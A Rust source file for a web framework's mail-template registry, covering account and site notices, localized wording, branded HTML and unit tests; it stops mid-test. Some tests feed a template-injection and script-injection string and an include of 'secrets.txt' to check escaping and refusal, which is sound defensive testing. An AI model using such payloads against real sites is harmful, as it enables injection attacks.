//! Named message templates: a subject, a text body and an optional HTML body, rendered with
//! [minijinja](https://docs.rs/minijinja).
//!
//! * Values are data, never template code: they are passed as the render context, and a
//!   value such as `{{ 7 * 7 }}` is printed as written.
//! * The HTML part auto-escapes every value; subject and text are plain text (a subject that
//!   would contain a line break is refused when the message is built).
//! * Undefined variables are errors (a typo in an override is caught at the first render),
//!   and rendering runs on a fuel budget so an override with a runaway loop stops.
//! * `include`, `import` and `extends` do not exist here (minijinja's `multi_template`
//!   feature is off), so a template cannot reach another template or a file.
//!
//! [`Templates::with_defaults`] holds the account templates the auth notifier uses
//! ([`ACCOUNT_TEMPLATES`]), written in the interface catalogue and rendered in the language of
//! the request that sends the mail; a site replaces any of them with [`Templates::set`]
//! (later, from configuration), and its template then wins in every language. Account HTML
//! uses the site's dark header, diamond mark, Georgia wordmark and orange action colour,
//! in tables and inline styles that common mail clients keep; the text part stays plain.

use std::collections::{BTreeMap, BTreeSet};
use std::fmt;
use std::sync::{Arc, PoisonError, RwLock};

use corlith_core::{Error, Message, Result, Text, msg};
use minijinja::{AutoEscape, Environment, UndefinedBehavior};
use serde::Serialize;

/// A template's three parts, as source text.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct MailTemplate {
    pub subject: String,
    pub text: String,
    pub html: Option<String>,
}

impl MailTemplate {
    pub fn new(subject: impl Into<String>, text: impl Into<String>) -> Self {
        Self {
            subject: subject.into(),
            text: text.into(),
            html: None,
        }
    }

    pub fn html(mut self, html: impl Into<String>) -> Self {
        self.html = Some(html.into());
        self
    }
}

/// A rendered template.
#[derive(Clone, PartialEq, Eq)]
pub struct Rendered {
    pub subject: String,
    pub text: String,
    pub html: Option<String>,
}

/// Bodies may hold tokens: only sizes are shown.
impl fmt::Debug for Rendered {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Rendered")
            .field("subject_chars", &self.subject.chars().count())
            .field("text_bytes", &self.text.len())
            .field("html_bytes", &self.html.as_ref().map(String::len))
            .finish()
    }
}

/// Instructions one render may execute before it is stopped.
const FUEL: u64 = 50_000;

/// Template names of the account notices (see the `auth` feature's `MailNotifier`):
/// verification link, sign-up attempt for a registered address, password reset link,
/// password changed, address changed (to the old one), the link that confirms an account's address,
/// an address asked for that has an account, the enrolment code of two-step sign-in,
/// and a change of two-step sign-in.
pub const ACCOUNT_TEMPLATES: [&str; 9] = [
    VERIFY_EMAIL,
    ALREADY_REGISTERED,
    PASSWORD_RESET,
    PASSWORD_CHANGED,
    ADDRESS_CHANGED,
    CONFIRM_ADDRESS,
    ADDRESS_IN_USE,
    TWO_STEP_ENROLMENT,
    TWO_STEP_CHANGED,
];
/// Variables: `site_name`, `link`, `expires_at`.
pub const VERIFY_EMAIL: &str = "account.verify_email";
/// Variables: `site_name`, `login_link`, `reset_link`.
pub const ALREADY_REGISTERED: &str = "account.already_registered";
/// Variables: `site_name`, `link`, `expires_at`.
pub const PASSWORD_RESET: &str = "account.password_reset";
/// Variables: `site_name`, `reset_link`.
pub const PASSWORD_CHANGED: &str = "account.password_changed";
/// Goes to the address the account had. Variables: `site_name`.
pub const ADDRESS_CHANGED: &str = "account.address_changed";
/// Goes to an address that may be a stranger's: says nothing of the account. Variables:
/// `site_name`, `link`, `expires_at`.
pub const CONFIRM_ADDRESS: &str = "account.confirm_address";
/// Goes to the account that has the address another one asked for. Variables: `site_name`.
pub const ADDRESS_IN_USE: &str = "account.address_in_use";
/// Variables: `site_name`, `code`, `expires_at`.
pub const TWO_STEP_ENROLMENT: &str = "account.two_step_enrolment";
/// Variables: `site_name`, `change` (one sentence), `reset_link`.
pub const TWO_STEP_CHANGED: &str = "account.two_step_changed";

/// Template names of what the site tells those who run it.
pub const SITE_TEMPLATES: [&str; 3] = [BACKUP_FAILED, BACKUP_FAILED_FIRST, REQUESTS_WAITING];
/// The scheduled backup failed. Variables: `site_name`, `link`, `last_good`.
pub const BACKUP_FAILED: &str = "site.backup_failed";
/// The same, and none ever succeeded. Variables: `site_name`, `link`.
pub const BACKUP_FAILED_FIRST: &str = "site.backup_failed_first";
/// Requests wait for a decision the reader may make. Variables: `site_name`, `count`, `links` (a
/// list), `inbox`. A link opens a page; none decides.
pub const REQUESTS_WAITING: &str = "site.requests_waiting";

/// The registry of named templates. Cheap to clone; clones share templates.
#[derive(Clone)]
pub struct Templates {
    inner: Arc<RwLock<Inner>>,
}

struct Inner {
    env: Environment<'static>,
    names: BTreeMap<String, bool>,
    /// The built-in templates nobody replaced: rendered from the catalogue, in the language
    /// of the request (the registered source is their English form).
    localized: BTreeSet<String>,
}

impl fmt::Debug for Templates {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Templates")
            .field("names", &self.names())
            .finish()
    }
}

fn environment() -> Environment<'static> {
    let mut env = Environment::new();
    env.set_auto_escape_callback(|name| {
        if name.ends_with(".html") {
            AutoEscape::Html
        } else {
            AutoEscape::None
        }
    });
    env.set_undefined_behavior(UndefinedBehavior::Strict);
    env.set_fuel(Some(FUEL));
    env
}

/// Template names: dot-separated lower-case `snake_case`.
fn check_name(name: &str) -> Result<()> {
    let valid = !name.is_empty()
        && name.len() <= 128
        && name.split('.').all(|segment| {
            segment.starts_with(|c: char| c.is_ascii_lowercase())
                && segment
                    .chars()
                    .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_')
        });
    if valid {
        Ok(())
    } else {
        Err(Error::invalid(
            "template",
            format!("`{name}` must be dot-separated lower-case snake_case"),
        ))
    }
}

fn template_error(name: &str, error: &minijinja::Error) -> Error {
    Error::invalid("template", format!("`{name}`: {error}"))
}

impl Default for Templates {
    fn default() -> Self {
        Self::new()
    }
}

impl Templates {
    /// No templates.
    pub fn new() -> Self {
        Self {
            inner: Arc::new(RwLock::new(Inner {
                env: environment(),
                names: BTreeMap::new(),
                localized: BTreeSet::new(),
            })),
        }
    }

    /// The built-in templates: of account mail and of what the site tells those who run it.
    pub fn with_defaults() -> Self {
        let templates = Self::new();
        for name in ACCOUNT_TEMPLATES.into_iter().chain(SITE_TEMPLATES) {
            let Some(template) = default_template(name) else {
                continue;
            };
            // The built-ins are tested to compile; a failure would be a bug caught by tests.
            match templates.set(name, template) {
                Ok(()) => {
                    let mut inner = templates
                        .inner
                        .write()
                        .unwrap_or_else(PoisonError::into_inner);
                    inner.localized.insert(name.to_owned());
                }
                Err(error) => {
                    tracing::error!(%error, "a built-in mail template does not compile");
                }
            }
        }
        templates
    }

    /// Add or replace template `name`. All parts are compiled first; on any error nothing
    /// changes.
    pub fn set(&self, name: &str, template: MailTemplate) -> Result<()> {
        check_name(name)?;
        let parts = [
            (format!("{name}.subject"), Some(template.subject)),
            (format!("{name}.txt"), Some(template.text)),
            (format!("{name}.html"), template.html),
        ];
        let mut scratch = environment();
        for (part, source) in &parts {
            if let Some(source) = source {
                scratch
                    .add_template_owned(part.clone(), source.clone())
                    .map_err(|error| template_error(name, &error))?;
            }
        }
        let mut inner = self.inner.write().unwrap_or_else(PoisonError::into_inner);
        let has_html = parts[2].1.is_some();
        for (part, source) in parts {
            match source {
                Some(source) => inner
                    .env
                    .add_template_owned(part, source)
                    .map_err(|error| template_error(name, &error))?,
                None => {
                    inner.env.remove_template(&part);
                }
            }
        }
        inner.names.insert(name.to_owned(), has_html);
        inner.localized.remove(name);
        Ok(())
    }

    /// Names of the registered templates, sorted.
    pub fn names(&self) -> Vec<String> {
        self.inner
            .read()
            .unwrap_or_else(PoisonError::into_inner)
            .names
            .keys()
            .cloned()
            .collect()
    }

    /// Render template `name` with `context` (any serializable value; values are escaped in
    /// the HTML part).
    pub fn render(&self, name: &str, context: &impl Serialize) -> Result<Rendered> {
        let inner = self.inner.read().unwrap_or_else(PoisonError::into_inner);
        let Some(has_html) = inner.names.get(name).copied() else {
            return Err(Error::not_found(format!("mail template `{name}`")));
        };
        let context = minijinja::Value::from(minijinja::value::Serde(context));
        // A built-in nobody replaced is made from the catalogue now, in the request's
        // language; anything else renders from its registered source.
        let own;
        let env = match inner.localized.contains(name) {
            true => match localized_environment(name) {
                Some(env) => {
                    own = env;
                    &own
                }
                None => &inner.env,
            },
            false => &inner.env,
        };
        let render = |part: &str| -> Result<String> {
            env.get_template(&format!("{name}.{part}"))
                .and_then(|template| template.render(&context))
                .map_err(|error| template_error(name, &error))
        };
        Ok(Rendered {
            // A subject is one line, whatever its template says (nineteenth review K9): a line
            // break would make the message refuse it, and the mail would not be sent.
            subject: one_line(&render("subject")?),
            text: render("txt")?,
            html: if has_html {
                Some(render("html")?)
            } else {
                None
            },
        })
    }
}

/// `text` on one line: every run of white space, line breaks included, is one space.
fn one_line(text: &str) -> String {
    text.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// An environment holding built-in template `name` in the current language (`None` when it
/// cannot be made: the registered English source is used).
fn localized_environment(name: &str) -> Option<Environment<'static>> {
    let template = default_template(name)?;
    let mut env = environment();
    env.add_template_owned(format!("{name}.subject"), template.subject)
        .ok()?;
    env.add_template_owned(format!("{name}.txt"), template.text)
        .ok()?;
    if let Some(html) = template.html {
        env.add_template_owned(format!("{name}.html"), html).ok()?;
    }
    Some(env)
}

/// The default templates are written in the interface catalogue (server scope, ids
/// `mail-…`): each part is made of catalogue messages in the language of the request that
/// renders it, and the result is template source like any site's own, so the placeholders
/// are still filled and (in the HTML part) escaped by the template engine.
///
/// A message is formatted with its placeholders as markers ([`Markers::var`]);
/// [`Markers::piece`] turns the formatted text into template source: its own braces are
/// written as template text and, for HTML, its `& < > "` escaped. A catalogue text can never
/// be template code (seventeenth review H1): a marker is a pair of private-use characters
/// (which no checked catalogue text may hold) around a random key made for this one build,
/// which no text can know, and a marker without the key is written as text.
const OPEN: char = '\u{E000}';
const CLOSE: char = '\u{E001}';
const SLOT_OPEN: char = '\u{E002}';
const SLOT_CLOSE: char = '\u{E003}';

/// The markers of one build of the default templates.
struct Markers {
    key: String,
}

impl Markers {
    fn new() -> Self {
        Self {
            key: uuid::Uuid::new_v4().simple().to_string(),
        }
    }

    /// The marker of template variable `name` inside a message argument.
    fn var(&self, name: &str) -> String {
        format!("{OPEN}{}{name}{CLOSE}", self.key)
    }

    /// The marker of anchor number `index` inside a message argument (HTML only).
    fn slot(&self, index: usize) -> String {
        format!("{SLOT_OPEN}{}{index}{SLOT_CLOSE}", self.key)
    }

    /// What a marker holds after this build's key (`None`: not one of this build's markers).
    fn own<'a>(&self, inner: &'a str) -> Option<&'a str> {
        inner.strip_prefix(self.key.as_str())
    }

    /// `message` in the current language as template source (`html`: for the HTML part, with
    /// `anchors` filling the message's [`slot`](Self::slot)s).
    fn piece(&self, message: Message, html: bool, anchors: &[Anchor]) -> String {
        let text = Text::from(message).current();
        let mut source = String::with_capacity(text.len());
        let mut chars = text.chars();
        while let Some(c) = chars.next() {
            match c {
                OPEN | SLOT_OPEN => {
                    let close = if c == OPEN { CLOSE } else { SLOT_CLOSE };
                    let inner: String = chars.by_ref().take_while(|c| *c != close).collect();
                    match self.own(&inner) {
                        Some(name)
                            if c == OPEN
                                && !name.is_empty()
                                && name.chars().all(|c| c.is_ascii_lowercase() || c == '_') =>
                        {
                            source.push_str(&format!("{{{{ {name} }}}}"));
                        }
                        Some(index) if c == SLOT_OPEN => {
                            if let Some(anchor) =
                                index.parse::<usize>().ok().and_then(|i| anchors.get(i))
                            {
                                source.push_str(
                                    &self.account_link(anchor.href, anchor.label.clone()),
                                );
                            }
                        }
                        _ => {
                            for c in inner.chars() {
                                push_text(&mut source, c, html);
                            }
                        }
                    }
                }
                other => push_text(&mut source, other, html),
            }
        }
        source
    }

    /// A link to the template variable `href`, labelled `label`.
    fn link(&self, href: &str, label: Message) -> String {
        format!(
            "<a href=\"{{{{ {href} }}}}\">{}</a>",
            self.piece(label, true, &[])
        )
    }

    /// The same link in the account-mail colour.
    fn account_link(&self, href: &str, label: Message) -> String {
        format!(
            "<a href=\"{{{{ {href} }}}}\" style=\"color:#8a3410;text-decoration:underline;\">{}</a>",
            self.piece(label, true, &[])
        )
    }

    /// The same link as a table-based button, for a message's main action.
    fn button(&self, href: &str, label: Message) -> String {
        format!(
            "<table role=\"presentation\" cellpadding=\"0\" cellspacing=\"0\" border=\"0\" \
             style=\"margin:8px 0 16px;\"><tr><td bgcolor=\"#9a3b12\" \
             style=\"background:#9a3b12;border-radius:6px;\">\
             <a href=\"{{{{ {href} }}}}\" style=\"display:inline-block;padding:12px 24px;\
             font-family:'Helvetica Neue',Arial,sans-serif;font-size:16px;font-weight:650;\
             line-height:1.4;color:#ffffff;text-decoration:none;\">{}</a></td></tr></table>",
            self.piece(label, true, &[])
        )
    }
}

/// Write text character `c` as template source: a brace as template text, and for HTML its
/// `& < > "` escaped.
fn push_text(source: &mut String, c: char, html: bool) {
    match c {
        '{' => source.push_str("{{ '{' }}"),
        '&' if html => source.push_str("&amp;"),
        '<' if html => source.push_str("&lt;"),
        '>' if html => source.push_str("&gt;"),
        '"' if html => source.push_str("&quot;"),
        other => source.push(other),
    }
}

/// A link in an HTML sentence: `label` linked to the template variable `href`.
struct Anchor {
    href: &'static str,
    label: Message,
}

/// Paragraphs of a text body: separated by a blank line, ending with a line break.
fn text_body(paragraphs: &[String]) -> String {
    format!("{}\n", paragraphs.join("\n\n"))
}

/// Paragraphs of an HTML body, each in `<p>…</p>`.
fn html_body(paragraphs: &[String]) -> String {
    paragraphs
        .iter()
        .map(|paragraph| format!("<p>{paragraph}</p>\n"))
        .collect()
}

/// Colours and type of the corlith.org marketing pages, written as inline styles and
/// tables so common mail clients keep them. The diamond is a character, not a rotated
/// box: many clients drop CSS transforms.
const ACCOUNT_PARAGRAPH: &str = "margin:0 0 16px;font-family:'Helvetica Neue',Arial,sans-serif;\
font-size:16px;line-height:1.6;color:#1a1d21;";

/// Account mail in the site's look: dark header, orange diamond, Georgia wordmark, cream
/// page. A paragraph that already starts with a tag (a button, a code) is left as it is.
fn account_html(paragraphs: &[String]) -> String {
    let mut body = String::new();
    for paragraph in paragraphs {
        if paragraph.starts_with('<') {
            body.push_str(paragraph);
            body.push('\n');
        } else {
            body.push_str("<p style=\"");
            body.push_str(ACCOUNT_PARAGRAPH);
            body.push_str("\">");
            body.push_str(paragraph);
            body.push_str("</p>\n");
        }
    }
    // Concatenate: `body` already holds `{{ site_name }}` and other template tags, which
    // `format!` would treat as its own placeholders.
    let mut html = String::from(
        "<!DOCTYPE html><html><head><meta charset=\"utf-8\">\
         <meta name=\"viewport\" content=\"width=device-width,initial-scale=1\"></head>\
         <body style=\"margin:0;padding:0;background:#fbfaf7;\">\
         <table role=\"presentation\" width=\"100%\" cellpadding=\"0\" cellspacing=\"0\" \
         border=\"0\" bgcolor=\"#fbfaf7\" style=\"background:#fbfaf7;\">\
         <tr><td align=\"center\" style=\"padding:24px 12px;\">\
         <table role=\"presentation\" width=\"560\" cellpadding=\"0\" cellspacing=\"0\" \
         border=\"0\" bgcolor=\"#ffffff\" style=\"width:100%;max-width:560px;background:#ffffff;\
         border:1px solid #e6e1d8;\">\
         <tr><td bgcolor=\"#1d1815\" style=\"background:#1d1815;padding:20px 28px;\">\
         <p style=\"margin:0;font-family:Georgia,'Times New Roman',serif;font-size:22px;\
         line-height:1.3;color:#f6efe6;\">\
         <span style=\"color:#e8955f;font-size:16px;padding-right:8px;\">&#9670;</span>\
         {{ site_name }}</p></td></tr>\
         <tr><td style=\"padding:28px;font-family:'Helvetica Neue',Arial,sans-serif;\
         font-size:16px;line-height:1.6;color:#1a1d21;\">",
    );
    html.push_str(&body);
    html.push_str(
        "</td></tr>\
         <tr><td bgcolor=\"#f0ede6\" style=\"background:#f0ede6;padding:16px 28px;\
         font-family:'Helvetica Neue',Arial,sans-serif;font-size:13px;line-height:1.5;\
         color:#4f555d;\">{{ site_name }}</td></tr>\
         </table></td></tr></table></body></html>",
    );
    html
}

/// The enrolment code, set in the heading face so it is easy to copy from the message.
fn account_code() -> String {
    "<p style=\"margin:8px 0 16px;font-family:Georgia,'Times New Roman',serif;font-size:28px;\
     letter-spacing:0.08em;color:#1a1d21;\"><strong>{{ code }}</strong></p>"
        .to_owned()
}

/// The built-in template `name`, in the current language.
fn default_template(name: &str) -> Option<MailTemplate> {
    let markers = Markers::new();
    let var = |name: &str| markers.var(name);
    let slot = |index: usize| markers.slot(index);
    let piece =
        |message: Message, html: bool, anchors: &[Anchor]| markers.piece(message, html, anchors);
    let link = |href: &str, label: Message| markers.link(href, label);
    let button = |href: &str, label: Message| markers.button(href, label);
    let site = || var("site_name");
    let text = |message: Message| piece(message, false, &[]);
    let html = |message: Message| piece(message, true, &[]);
    let hello = || (text(msg!("mail-greeting")), html(msg!("mail-greeting")));
    let (hello_text, hello_html) = hello();
    Some(match name {
        CONFIRM_ADDRESS => {
            let intro = || msg!("mail-confirm-address-intro", site_name = site());
            let outro = || msg!("mail-confirm-address-outro", expires_at = var("expires_at"));
            MailTemplate::new(
                text(msg!("mail-confirm-address-subject", site_name = site())),
                text_body(&[
                    hello_text,
                    text(intro()),
                    "{{ link }}".to_owned(),
                    text(outro()),
                ]),
            )
            .html(account_html(&[
                hello_html,
                html(intro()),
                button("link", msg!("mail-confirm-address-link-label")),
                html(outro()),
            ]))
        }
        ADDRESS_IN_USE => {
            let intro = || msg!("mail-address-in-use-intro", site_name = site());
            let ignore = || msg!("mail-address-in-use-ignore");
            MailTemplate::new(
                text(msg!("mail-address-in-use-subject", site_name = site())),
                text_body(&[hello_text, text(intro()), text(ignore())]),
            )
            .html(account_html(&[hello_html, html(intro()), html(ignore())]))
        }
        VERIFY_EMAIL => {
            let intro = || msg!("mail-verify-intro", site_name = site());
            let outro = || msg!("mail-verify-outro", expires_at = var("expires_at"));
            MailTemplate::new(
                text(msg!("mail-verify-subject", site_name = site())),
                text_body(&[
                    hello_text,
                    text(intro()),
                    "{{ link }}".to_owned(),
                    text(outro()),
                ]),
            )
            .html(account_html(&[
                hello_html,
                html(intro()),
                button("link", msg!("mail-verify-link-label")),
                html(outro()),
            ]))
        }
        ALREADY_REGISTERED => {
            let intro = || msg!("mail-already-intro", site_name = site());
            let anchors = [
                Anchor {
                    href: "login_link",
                    label: msg!("mail-already-sign-in-label"),
                },
                Anchor {
                    href: "reset_link",
                    label: msg!("mail-already-reset-label"),
                },
            ];
            MailTemplate::new(
                text(msg!("mail-already-subject", site_name = site())),
                text_body(&[
                    hello_text,
                    text(intro()),
                    format!(
                        "{}\n{{{{ login_link }}}}",
                        text(msg!("mail-already-text-sign-in"))
                    ),
                    format!(
                        "{}\n{{{{ reset_link }}}}",
                        text(msg!("mail-already-text-reset"))
                    ),
                    text(msg!("mail-already-ignore")),
                ]),
            )
            .html(account_html(&[
                hello_html,
                html(intro()),
                piece(
                    msg!(
                        "mail-already-html-choice",
                        sign_in = slot(0),
                        reset = slot(1)
                    ),
                    true,
                    &anchors,
                ),
                html(msg!("mail-already-ignore")),
            ]))
        }
        PASSWORD_RESET => {
            let outro = || msg!("mail-reset-outro", expires_at = var("expires_at"));
            MailTemplate::new(
                text(msg!("mail-reset-subject", site_name = site())),
                text_body(&[
                    hello_text,
                    text(msg!("mail-reset-text-intro", site_name = site())),
                    "{{ link }}".to_owned(),
                    text(outro()),
                ]),
            )
            .html(account_html(&[
                hello_html,
                html(msg!("mail-reset-html-intro", site_name = site())),
                button("link", msg!("mail-reset-link-label")),
                html(outro()),
            ]))
        }
        PASSWORD_CHANGED => {
            let intro = || msg!("mail-changed-intro", site_name = site());
            let anchors = [Anchor {
                href: "reset_link",
                label: msg!("mail-changed-reset-label"),
            }];
            MailTemplate::new(
                text(msg!("mail-changed-subject", site_name = site())),
                text_body(&[
                    hello_text,
                    text(intro()),
                    format!(
                        "{}\n{{{{ reset_link }}}}",
                        text(msg!("mail-changed-text-warning"))
                    ),
                ]),
            )
            .html(account_html(&[
                hello_html,
                html(intro()),
                piece(
                    msg!("mail-changed-html-warning", reset = slot(0)),
                    true,
                    &anchors,
                ),
            ]))
        }
        ADDRESS_CHANGED => {
            let intro = || msg!("mail-address-intro", site_name = site());
            let warning = || msg!("mail-address-warning");
            MailTemplate::new(
                text(msg!("mail-address-subject", site_name = site())),
                text_body(&[hello_text, text(intro()), text(warning())]),
            )
            .html(account_html(&[hello_html, html(intro()), html(warning())]))
        }
        TWO_STEP_ENROLMENT => {
            let intro = || msg!("mail-enrol-intro", site_name = site());
            let outro = || msg!("mail-enrol-outro", expires_at = var("expires_at"));
            MailTemplate::new(
                text(msg!("mail-enrol-subject", site_name = site())),
                text_body(&[
                    hello_text,
                    text(intro()),
                    "{{ code }}".to_owned(),
                    text(outro()),
                ]),
            )
            .html(account_html(&[
                hello_html,
                html(intro()),
                account_code(),
                html(outro()),
            ]))
        }
        TWO_STEP_CHANGED => {
            let anchors = [Anchor {
                href: "reset_link",
                label: msg!("mail-two-step-reset-label"),
            }];
            MailTemplate::new(
                text(msg!("mail-two-step-subject", site_name = site())),
                text_body(&[
                    hello_text,
                    "{{ change }}".to_owned(),
                    format!(
                        "{}\n{{{{ reset_link }}}}",
                        text(msg!("mail-two-step-text-warning"))
                    ),
                ]),
            )
            .html(account_html(&[
                hello_html,
                "{{ change }}".to_owned(),
                piece(
                    msg!("mail-two-step-html-warning", reset = slot(0)),
                    true,
                    &anchors,
                ),
            ]))
        }
        BACKUP_FAILED | BACKUP_FAILED_FIRST => {
            let intro = || msg!("mail-backup-intro", site_name = site());
            let last = || match name {
                BACKUP_FAILED => msg!("mail-backup-last", last_good = var("last_good")),
                _ => msg!("mail-backup-never"),
            };
            let look = || msg!("mail-backup-look");
            MailTemplate::new(
                text(msg!("mail-backup-subject", site_name = site())),
                text_body(&[
                    hello_text,
                    text(intro()),
                    text(last()),
                    text(look()),
                    "{{ link }}".to_owned(),
                ]),
            )
            .html(html_body(&[
                hello_html,
                html(intro()),
                html(last()),
                html(look()),
                link("link", msg!("mail-backup-link-label")),
            ]))
        }
        REQUESTS_WAITING => {
            let intro = || {
                msg!(
                    "mail-requests-intro",
                    site_name = site(),
                    count = var("count")
                )
            };
            let sign_in = || msg!("mail-requests-sign-in");
            MailTemplate::new(
                text(msg!("mail-requests-subject", site_name = site())),
                text_body(&[
                    hello_text,
                    text(intro()),
                    "{% for link in links %}{{ link }}\n{% endfor %}".to_owned(),
                    format!("{}\n{{{{ inbox }}}}", text(msg!("mail-requests-all"))),
                    text(sign_in()),
                ]),
            )
            .html(html_body(&[
                hello_html,
                html(intro()),
                "{% for link in links %}<a href=\"{{ link }}\">{{ link }}</a><br>{% endfor %}"
                    .to_owned(),
                link("inbox", msg!("mail-requests-all-label")),
                html(sign_in()),
            ]))
        }
        _ => return None,
    })
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;

    #[test]
    fn values_are_data_and_escaped_in_html() {
        let templates = Templates::new();
        templates
            .set(
                "greeting",
                MailTemplate::new("Hi {{ name }}", "Hi {{ name }}!").html("<p>Hi {{ name }}</p>"),
            )
            .expect("compiles");
        let hostile = "{{ 7 * 7 }}<script>alert(1)</script>{% raw %}";
        let rendered = templates
            .render("greeting", &json!({ "name": hostile }))
            .expect("renders");
        assert_eq!(rendered.text, format!("Hi {hostile}!"));
        assert_eq!(rendered.subject, format!("Hi {hostile}"));
        let html = rendered.html.expect("html part");
        assert!(!html.contains("<script>"), "{html}");
        assert!(html.contains("&lt;script&gt;"), "{html}");
        assert!(html.contains("{{ 7 * 7 }}"), "not evaluated: {html}");
        assert!(
            !format!(
                "{:?}",
                Rendered {
                    subject: "s".into(),
                    text: "secret".into(),
                    html: None
                }
            )
            .contains("secret")
        );
    }

    #[test]
    fn undefined_variables_bad_syntax_and_runaway_loops_fail() {
        let templates = Templates::new();
        templates
            .set("strict", MailTemplate::new("x", "{{ missing }}"))
            .expect("compiles");
        assert!(matches!(
            templates.render("strict", &json!({})),
            Err(Error::Validation(_))
        ));
        let broken = templates.set("broken", MailTemplate::new("{{ unclosed", "x"));
        assert!(broken.is_err());
        assert_eq!(templates.names(), ["strict"], "nothing added on error");
        templates
            .set(
                "spin",
                MailTemplate::new("x", "{% for a in range(100000) %}{% for b in range(100000) %}.{% endfor %}{% endfor %}"),
            )
            .expect("compiles");
        assert!(templates.render("spin", &json!({})).is_err(), "out of fuel");
        assert!(matches!(
            templates.render("nope", &json!({})),
            Err(Error::NotFound(_))
        ));
        assert!(
            templates
                .set("Bad Name", MailTemplate::new("x", "y"))
                .is_err()
        );
        // Includes are not even part of the template language here.
        assert!(
            templates
                .set(
                    "include.attempt",
                    MailTemplate::new("x", "{% include 'secrets.txt' %}")
                )
                .is_err()
        );
    }

    #[test]
    fn overrides_replace_parts_and_defaults_render() {
        let templates = Templates::with_defaults();
        assert_eq!(
            templates.names().len(),
            ACCOUNT_TEMPLATES.len() + SITE_TEMPLATES.len()
        );
        for name in ACCOUNT_TEMPLATES.into_iter().chain(SITE_TEMPLATES) {
            let rendered = templates
                .render(
                    name,
                    &json!({
                        "site_name": "Example",
                        "link": "https://example.com/l?token=abc",
                        "expires_at": "2026-01-01 00:00 UTC",
                        "login_link": "https://example.com/login",
                        "reset_link": "https://example.com/reset",
                        "signup_link": "https://example.com/signup",
                        "username": "alice",
                        "code": "ABCD-EFGH-JKLM-NPQR",
                        "change": "An authenticator was set up.",
                        "last_good": "2026-01-01 00:00 UTC",
                        "count": 2,
                        "links": ["https://example.com/1", "https://example.com/2"],
                        "inbox": "https://example.com/all",
                    }),
                )
                .expect(name);
            assert!(rendered.subject.contains("Example"), "{name}");
            assert!(rendered.html.is_some(), "{name}");
        }
        templates
            .set(
                VERIFY_EMAIL,
                MailTemplate::new("Custom {{ site_name }}", "Go: {{ link }}"),
            )
            .expect("override");
        let custom = templates
            .render(VERIFY_EMAIL, &json!({ "site_name": "S", "link": "L" }))
            .expect("renders");
        assert_eq!(
            (custom.subject.as_str(), custom.text.as_str()),
            ("Custom S", "Go: L")
        );
        assert_eq!(custom.html, None, "the override has no HTML part");
        assert!(format!("{templates:?}").contains(VERIFY_EMAIL));
        assert_eq!(Templates::default().names().len(), 0);
    }

    #[test]
    fn default_wording_and_escaping_are_those_of_the_catalogue() {
        let templates = Templates::with_defaults();
        let rendered = templates
            .render(
                PASSWORD_CHANGED,
                &json!({ "site_name": "A <b> & \"B\" {{ x }}", "reset_link": "https://e.com/?a=1&b=2" }),
            )
            .expect("renders");
        assert_eq!(
            rendered.subject,
            "Your A <b> & \"B\" {{ x }} password was changed"
        );
        assert_eq!(
            rendered.text,
            "Hello,\n\nThe password of your A <b> & \"B\" {{ x }} account was just changed.\n\n\
             If this was not you, reset your password now and review your account:\n\
             https://e.com/?a=1&b=2"
        );
        let html = rendered.html.expect("html part");
        assert!(html.contains("<!DOCTYPE html>"), "{html}");
        assert!(html.contains("Georgia"), "{html}");
        assert!(html.contains("#1d1815"), "{html}");
        assert!(
            html.contains("#9a3b12") || html.contains("#8a3410"),
            "{html}"
        );
        assert!(html.contains("&#9670;"), "{html}");
        assert!(
            html.contains("A &lt;b&gt; &amp; &quot;B&quot; {{ x }}"),
            "{html}"
        );
        assert!(
            html.contains(
                "<a href=\"https:&#x2f;&#x2f;e.com&#x2f;?a=1&amp;b=2\" \
                 style=\"color:#8a3410;text-decoration:underline;\">reset your password now</a>"
            ),
            "{html}"
        );
        assert!(!html.contains("<b>"), "{html}");
    }

    #[test]
    fn account_html_carries_the_site_brand_and_keeps_plain_text() {
        let templates = Templates::with_defaults();
        let context = json!({
            "site_name": "Corlith",
            "link": "https://corlith.org/account/verify?token=abc",
            "expires_at": "2026-01-01 00:00 UTC",
            "login_link": "https://corlith.org/login",
            "reset_link": "https://corlith.org/forgot-password",
            "code": "ABCD-EFGH",
            "change": "An authenticator was set up.",
        });
        for name in ACCOUNT_TEMPLATES {
            let rendered = templates.render(name, &context).expect(name);
            let html = rendered.html.expect(name);
            assert!(html.contains("<!DOCTYPE html>"), "{name}: {html}");
            assert!(html.contains("#1d1815"), "{name}: {html}");
            assert!(html.contains("#fbfaf7"), "{name}: {html}");
            assert!(html.contains("Georgia"), "{name}: {html}");
            assert!(html.contains("&#9670;"), "{name}: {html}");
            assert!(html.contains("Corlith"), "{name}: {html}");
            assert!(
                rendered.text.starts_with("Hello,"),
                "{name}: {}",
                rendered.text
            );
            assert!(
                !rendered.text.contains("<!DOCTYPE"),
                "{name}: plain text must stay plain"
            );
        }
        let verify = templates
            .render(VERIFY_EMAIL, &context)
            .expect("verify")
            .html
            .expect("html");
        assert!(verify.contains("background:#9a3b12"), "{verify}");
        assert!(verify.contains("Confirm my address"), "{verify}");
        let reset = templates
            .render(PASSWORD_RESET, &context)
            .expect("reset")
            .html
            .expect("html");
        assert!(reset.contains("Choose a new password"), "{reset}");
        let site = templates
            .render(
                BACKUP_FAILED,
                &json!({
                    "site_name": "Corlith",
                    "link": "https://corlith.org/admin",
                    "last_good": "2026-01-01 00:00 UTC",
                }),
            )
            .expect("backup")
            .html
            .expect("html");
        assert!(
            site.starts_with("<p>Hello,</p>"),
            "operator mail keeps the plain HTML body: {site}"
        );
    }

    /// Smuggled past the catalogue checks (which refuse private-use characters): an override
    /// holding the old fixed markers, as `\u{E000}name\u{E001}` was once read as a variable.
    fn smuggled(id: &str, text: &str) -> (String, corlith_i18n::Checked) {
        let resource =
            corlith_i18n::FluentResource::try_new(format!("{id} = {text}\n")).expect("parses");
        (
            "en".to_owned(),
            corlith_i18n::Checked {
                scope: corlith_i18n::Scope::Server,
                resource: Arc::new(resource),
            },
        )
    }

    /// Nineteenth review K9: a subject whose catalogue text breaks lines (an override checked
    /// before subjects were single lines) is made one line, so the mail is still sent.
    #[tokio::test]
    async fn a_subject_is_one_line_whatever_its_text() {
        let additions = corlith_i18n::Additions {
